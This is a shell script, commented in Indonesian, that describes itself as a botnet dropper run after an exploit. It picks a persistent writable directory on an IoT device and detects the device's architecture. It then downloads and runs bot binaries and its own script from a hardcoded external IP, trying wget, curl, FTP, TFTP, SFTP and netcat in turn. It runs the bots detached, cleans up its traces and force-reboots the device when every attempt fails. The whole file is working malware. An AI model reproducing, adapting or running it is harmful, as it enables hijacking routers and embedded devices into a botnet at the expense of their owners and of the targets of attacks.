#!/bin/sh
# payload.sh - dropper botnet (dieksekusi loader / modul CVE setelah exploit).
#   1) pilih persist_dir (skor /proc/mounts)
#   2) mode arg: deteksi arch -> unduh hiddenbin/Space.<arch> lewat semua
#      metode koneksi -> jalankan -> kalau output kosong coba arch lain (arch tak
#      dikenal = coba semua) -> semua gagal: rm -rf * && reboot
#   3) tanpa arg: pindah ke dir writable, unduh payload.sh, eksekusi arg Telnet
# Kompatibel busybox lama (hush): tanpa fungsi, tanpa $( ), tanpa $(( )).
# Env: H (host default 103.52.114.138) P (port default 80)
#      FTP_USER/FTP_PASS, TFTP_HOST, SFTP_USER/SFTP_HOST, REBOOT_CMD (uji lokal)

H=${H:-103.52.114.138}
P=${P:-80}
URL=${URL:-http://$H:$P/payload.sh}
BINROOT=${BINROOT:-$H:$P/hiddenbin}

# ---------- 1. persist_dir terbaik yang writable ----------
persist_dir=""; best_score=-1
if [ -r /proc/mounts ]; then
  while read dev mnt fstype opts rest; do
    case $fstype in
      ext4) score=10;; ext3) score=9;; ext2) score=8;;
      jffs2) score=7;; ubifs|yaffs2|yaffs) score=6;;
      vfat|fat|exfat) score=5;; *) continue;;
    esac
    case $mnt in
      /data|/etc|/mnt/mtd) score=13;; /cache) score=12;; /mnt) score=11;;
    esac
    if [ -w "$mnt" ] && [ $score -gt $best_score ]; then
      best_score=$score; persist_dir="$mnt"
    fi
  done < /proc/mounts
fi
[ -n "$persist_dir" ] || persist_dir="/tmp"

# ---------- 2. dir kerja writable + bisa exec ----------
W=""
for t in "$persist_dir" /tmp /var/tmp /dev/shm /data /cache; do
  [ -d "$t" ] && [ -w "$t" ] || continue
  f=$t/.t$$
  echo '#!/bin/sh' > "$f" 2>/dev/null
  echo 'exit 0' >> "$f" 2>/dev/null
  chmod 755 "$f" 2>/dev/null
  if "$f" 2>/dev/null; then W=$t; rm -f "$f" 2>/dev/null; break; fi
  rm -f "$f" 2>/dev/null
done
[ -n "$W" ] || W=/tmp
cd "$W" || cd /tmp
rm -f .out$$ 2>/dev/null

# ---------- 3. daftar job: payload (bootstrap) atau arch mesin ----------
if [ $# -eq 0 ]; then
  MODE=boot
  JOBS="__payload"
  rm -rf xse.* 2>/dev/null
else
  MODE=work
  TAG=${1:-Telnet}
  # id bot = nama arch yang benar-benar dipilih ($a), agar CNC detectArch cocok
  m=`uname -m 2>/dev/null`
  case "$m" in
    x86_64|amd64)   L="x86_64 x86" ;;
    i[3-6]86)       L="x86 x86_64" ;;
    aarch64|arm64)  L="aarch64" ;;
    armv7*|armv8l)  L="arm7 arm6 arm5 arm" ;;
    armv6*)         L="arm6 arm5 arm" ;;
    armv5*|armv4*|arm) L="arm5 arm" ;;
    mips)           L="mips mpsl" ;;
    mipsel|mipsle)  L="mpsl" ;;
    ppc|powerpc|ppc64*) L="ppc" ;;
    *)              L="x86_64 x86 aarch64 arm7 arm6 arm5 arm mips mpsl ppc" ;;
  esac
  JOBS="$L"
fi

# ---------- 4. loop download (semua metode) ----------
# urutan: wget -> busybox wget -> curl -> busybox curl -> ftpget/ftp -> tftp -> sftp -> nc
for a in $JOBS; do
  if [ "$a" = "__payload" ]; then
    u="$URL"; o="payload.sh"; rp="/payload.sh"
  else
    u="http://$BINROOT/Space.$a"; o="xse.$a"; rp="/hiddenbin/Space.$a"
  fi
  ok=0
  rm -f "$o" 2>/dev/null

  wget -q -T 8 -O "$o" "$u" 2>/dev/null && [ -s "$o" ] && ok=1
  if [ $ok = 0 ]; then
    busybox wget -q -T 8 -O "$o" "$u" 2>/dev/null && [ -s "$o" ] && ok=1
  fi
  if [ $ok = 0 ]; then
    curl -sk -m 10 -o "$o" "$u" 2>/dev/null && [ -s "$o" ] && ok=1
  fi
  if [ $ok = 0 ]; then
    busybox curl -sk -m 10 -o "$o" "$u" 2>/dev/null && [ -s "$o" ] && ok=1
  fi
  if [ $ok = 0 ] && [ -n "$FTP_USER" ]; then
    busybox ftpget -u "$FTP_USER" -p "$FTP_PASS" "${FTP_HOST:-$H}" "$o" "$rp" >/dev/null 2>&1 &&
      [ -s "$o" ] && ok=1
    if [ $ok = 0 ]; then
      { echo "user $FTP_USER $FTP_PASS"; echo bin; echo "get $rp $o"; echo bye; } |
        ftp -n "${FTP_HOST:-$H}" >/dev/null 2>&1 && [ -s "$o" ] && ok=1
    fi
  fi
  if [ $ok = 0 ]; then
    tftp -g -l "$o" -r "$rp" "${TFTP_HOST:-$H}" >/dev/null 2>&1 && [ -s "$o" ] && ok=1
    if [ $ok = 0 ]; then
      busybox tftp -g -l "$o" -r "$rp" "${TFTP_HOST:-$H}" >/dev/null 2>&1 && [ -s "$o" ] && ok=1
    fi
  fi
  if [ $ok = 0 ] && [ -n "$SFTP_USER" ]; then
    { echo "get $rp $o"; echo bye; } | sftp -b - "${SFTP_USER}@${SFTP_HOST:-$H}" >/dev/null 2>&1 &&
      [ -s "$o" ] && ok=1
  fi
  if [ $ok = 0 ]; then
    { echo "GET $rp HTTP/1.0"; echo "Host: $H"; echo; } |
      nc -w 15 "$H" "$P" 2>/dev/null | sed '1,/^\r$/d' > "$o" 2>/dev/null && [ -s "$o" ] && ok=1
  fi

  if [ $ok = 0 ]; then
    rm -f "$o" 2>/dev/null
    if [ "$MODE" = boot ]; then
      exit 0
    fi
    continue
  fi

  if [ "$MODE" = boot ]; then
    chmod 777 payload.sh 2>/dev/null
    sh payload.sh Telnet
    ./payload.sh Telnet
    exit 0
  fi

  sz=`wc -c < "$o" 2>/dev/null | tr -d ' '`
  if [ -z "$sz" ] || [ "$sz" -lt 20000 ] 2>/dev/null; then
    rm -f "$o" 2>/dev/null
    continue
  fi
  chmod 755 "$o" 2>/dev/null
  if command -v setsid >/dev/null 2>&1; then
    setsid "./$o" $a > .out$$ 2>&1 < /dev/null &
  elif command -v nohup >/dev/null 2>&1; then
    nohup "./$o" $a > .out$$ 2>&1 < /dev/null &
  else
    "./$o" $a > .out$$ 2>&1 &
  fi
  sleep 2
  if [ -s .out$$ ]; then
    rm -f .out$$ 2>/dev/null
    exit 0
  fi
  rm -f .out$$ "$o" 2>/dev/null
done

# ---------- 5. semua arch gagal / no output: bersihkan & reboot ----------
# bersihkan hanya artefak kita — JANGAN rm -rf * (bisa menghapus config router bila W = flash)
rm -rf xse.* .out* payload.sh .t$$ 2>/dev/null
${REBOOT_CMD:-reboot -f} 2>/dev/null || reboot -f 2>/dev/null || busybox reboot -f 2>/dev/null
exit 1
